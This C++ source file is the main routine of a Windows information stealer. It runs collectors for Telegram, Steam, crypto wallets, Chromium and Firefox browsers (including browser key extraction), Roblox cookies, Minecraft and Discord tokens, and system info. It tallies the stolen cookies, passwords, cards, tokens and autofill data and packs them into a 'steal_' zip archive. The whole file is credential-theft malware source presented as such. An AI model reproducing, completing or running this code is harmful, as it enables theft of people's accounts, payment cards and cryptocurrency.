#include "collector.hpp"

// ---------- main ----------

bool make_temp_stage(fs::path& stage) {
    std::error_code ec;
    fs::path base = fs::temp_directory_path(ec);
    for (int i = 0; i < 100; ++i) {
        fs::path candidate = base / ("oll_" + std::to_string(GetCurrentProcessId()) + "_" + std::to_string(i));
        if (!fs::create_directory(candidate, ec)) continue;
        stage = candidate;
        return true;
    }
    return false;
}

int run() {
    fs::path stage;
    if (!make_temp_stage(stage)) { failmsg("temp stage failed"); return 1; }
    fs::path work = stage / "work";
    std::error_code ec;
    fs::create_directories(work, ec);
    fs::path accounts = stage / "accounts";
    try {
        // independent collectors run concurrently — disjoint stage subdirs,
        // read-only over their own trees; LOG is mutex-guarded
        int telegram = 0, steam = 0, wallets = 0;
        std::thread tg([&] { telegram = collect_telegram(stage); });
        std::thread st([&] { steam = collect_steam(stage); });
        std::thread wl([&] { wallets = collect_wallets(stage); });
        if (!vss_prepare_all()) wait_for_browser_exit(watchdog_timeout_seconds());
        fs::path abe_out = stage / "abe";
        run_abe_engine(stage);
        collect_chromium(stage, abe_out, work);
        std::vector<Bytes> all_keys;
        for (const auto& spec : CHROMIUM_SPECS)
            for (const auto& root : browser_roots_for_spec(spec)) {
                fs::path state = root / "Local State";
                if (fs::exists(state, ec))
                    for (const auto& key : chrome_keys(state, spec.name, work)) add_key(all_keys, key);
            }
        collect_firefox(stage);
        vss_cleanup();
        write_roblox_cookies(accounts);
        tg.join();
        st.join();
        wl.join();
        collect_minecraft(stage);
        int minecraft = write_minecraft_accounts(accounts);
        int discord = collect_discord(accounts, all_keys);
        copy_extra(stage);
        system_info(stage);
        std::vector<std::vector<std::string>> summary;
        for (const auto& [label, values] : COUNT_LIST) {
            if (values.cookies) summary.push_back({label, "cookies", std::to_string(values.cookies)});
            if (values.passwords) summary.push_back({label, "passwords", std::to_string(values.passwords)});
            if (values.cards) summary.push_back({label, "cards", std::to_string(values.cards)});
            if (values.tokens) summary.push_back({label, "tokens", std::to_string(values.tokens)});
            if (values.logins) summary.push_back({label, "logins", std::to_string(values.logins)});
            if (values.history) summary.push_back({label, "history", std::to_string(values.history)});
            if (values.autofill) summary.push_back({label, "autofill", std::to_string(values.autofill)});
        }
        summary.push_back({"discord", "tokens", std::to_string(discord)});
        if (!ROBLOX_COOKIE_ROWS.empty())
            summary.push_back({"roblox", "cookies", std::to_string(ROBLOX_COOKIE_ROWS.size())});
        if (minecraft > 0)
            summary.push_back({"minecraft", "tokens", std::to_string(minecraft)});
        if (telegram > 0)
            summary.push_back({"telegram", "files", std::to_string(telegram)});
        if (steam > 0)
            summary.push_back({"steam", "files", std::to_string(steam)});
        if (wallets > 0)
            summary.push_back({"wallets", "vaults", std::to_string(wallets)});
        write_wallets(accounts);
        summary.push_back({"errors", "count", std::to_string(ERR.size())});
        for (const auto& error : ERR) summary.push_back({"error", "-", error});
        write_json_table(stage / "summary.json", {"section", "item", "count"}, summary);
        write_json_lines(stage / "debug.json", LOG);
        std::vector<ZipEntry> entries;
        std::vector<fs::path> files;
        for (fs::recursive_directory_iterator it(stage, ec), end; it != end && !ec; it.increment(ec))
            if (it->is_regular_file()) files.push_back(it->path());
        std::sort(files.begin(), files.end());
        for (const auto& f : files) {
            std::ifstream in(f, std::ios::binary);
            Bytes data((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
            std::string name = fs::relative(f, stage).generic_string();
            entries.push_back({name, data, crc32_bytes(data)});
        }
        fs::path out = BASE / ("steal_" + STAMP + ".zip");
        write_zip(out, entries);
        try { std::cout << "zip: " << out.string() << std::endl; } catch (...) {}
    } catch (const std::exception& e) {
        vss_cleanup();
        failmsg(std::string("fatal: ") + e.what());
        std::ofstream f(BASE / "crash.txt", std::ios::binary);
        f << e.what();
    } catch (...) {
        vss_cleanup();
        std::ofstream f(BASE / "crash.txt", std::ios::binary);
        f << "unknown exception";
    }
    fs::remove_all(stage, ec);
    return 0;
}

int main() {
    char exe_path[32768]{};
    DWORD n = GetModuleFileNameA(nullptr, exe_path, sizeof(exe_path));
    BASE = fs::path(std::string(exe_path, n)).parent_path();
    LOCAL = fs::path(env_or("LOCALAPPDATA", (fs::path(env_or("USERPROFILE", "")) / "AppData" / "Local").string()));
    ROAM = fs::path(env_or("APPDATA", (fs::path(env_or("USERPROFILE", "")) / "AppData" / "Roaming").string()));
    HOME = fs::path(env_or("USERPROFILE", (ROAM / ".." / "..").lexically_normal().string()));
    PROGRAM_ROOTS = program_roots();
    CHROMIUM_SPECS = chromium_specs();
    STAMP = now_string("%Y%m%d_%H%M%S");
    return run();
}
